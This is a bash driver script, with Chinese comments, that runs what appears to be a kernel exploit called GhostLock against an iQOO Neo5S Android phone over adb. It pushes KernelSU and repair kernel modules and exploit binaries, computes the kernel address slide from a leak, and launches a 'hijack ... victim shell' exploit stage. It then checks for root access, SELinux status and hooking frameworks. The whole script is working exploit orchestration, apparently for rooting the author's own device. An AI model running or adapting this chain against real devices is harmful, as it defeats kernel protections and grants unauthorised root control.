#!/bin/bash
# v62: 标准流程 + fixuts（修 GhostLock 打靶写坏的 uts.sysname）
export MSYS_NO_PATHCONV=1
ADB="D:/Data/SDK/Android/platform-tools/adb.exe"
W="D:/Data/Work/Project/IQOO-Neo5S/ghostlock"
cd "$W" || exit 1
echo "=== v70 full stack (KSU + Vector daemon + soft reboot) start $(date) ==="
"$ADB" reboot
sleep 45
for i in $(seq 1 60); do
  B=$("$ADB" shell getprop sys.boot_completed 2>/dev/null | tr -d '\r')
  echo "booted iter=$i (b=$B)"
  [ "$B" = "1" ] && break
  sleep 3
done
for i in $(seq 1 30); do
  L=$("$ADB" shell cat /proc/loadavg 2>/dev/null | awk '{print int($1)}')
  echo "load iter $i = $L"
  if [ -n "$L" ] && [ "$L" -lt 8 ]; then echo "LOAD OK"; break; fi
  if [ "$i" -ge 20 ]; then echo "LOAD TIMEOUT, go anyway"; break; fi
  sleep 5
done
"$ADB" push ../ksu-build/kernelsu_dev.ko /data/local/tmp/kernelsu_dev.ko 2>&1
"$ADB" push ../ksu-build/fixuts_dev.ko /data/local/tmp/fixuts_dev.ko 2>&1
"$ADB" push post_full.sh /data/local/tmp/post_full.sh 2>&1
"$ADB" push build/kstest /data/local/tmp/kstest 2>&1
"$ADB" shell 'chmod 755 /data/local/tmp/post_full.sh; ls -l /data/local/tmp/kernelsu_dev.ko /data/local/tmp/absmod'
"$ADB" push build/perfips /data/local/tmp/perfips 2>&1
"$ADB" shell 'chmod 755 /data/local/tmp/perfips; rm -f /data/local/tmp/ips.txt; /data/local/tmp/perfips 15 173 > /data/local/tmp/ips.txt'
"$ADB" pull /data/local/tmp/ips.txt "$W/ips70.txt" 2>&1 | tail -1
SLIDE=$(python "$W/slide_neo5s.py" "$W/ips70.txt" 2>&1 | tail -1)
echo "SLIDE_RESULT: $SLIDE"
S=$(echo "$SLIDE" | grep -oE 'SLIDE [0-9a-f]+' | awk '{print $2}')
echo "S=$S"
if [ -z "$S" ]; then echo "NO SLIDE, abort"; exit 2; fi
"$ADB" push build/prbin /data/local/tmp/pr 2>&1
"$ADB" shell "chmod 755 /data/local/tmp/pr; rm -f /data/local/tmp/pr.log; date; /data/local/tmp/pr $S hammer hijack shape2 sen victim shell ph2=0 ncopy5 shots=25 maxr=8 nph=7 rounds=200 wcpu=6 mcpu=0 kids post=/data/local/tmp/post_full.sh"
echo "PR RC=$?"
"$ADB" wait-for-device
sleep 8
"$ADB" shell 'echo "=== probe-new ==="; cat /data/local/ksu_probe.txt 2>&1; echo "=== prev ==="; cat /data/local/prev_probe.txt 2>&1; echo "=== absmod ==="; cat /data/local/absmod_probe.out 2>&1; echo "=== pr tail ==="; tail -12 /data/local/tmp/pr.log 2>&1' 2>&1
echo "--- wait soft reboot ---"
"$ADB" wait-for-device
sleep 100
"$ADB" shell 'getprop sys.boot_completed; getenforce; echo "=== znctl ==="; /data/adb/ksu/bin/znctl status 2>&1 | head -20; echo "=== cli ==="; su -c "/data/adb/lspd/cli status" 2>&1 | head -8; echo "=== maps ==="; grep -c vector /proc/$(pidof system_server)/maps 2>&1'
echo "done $(date)"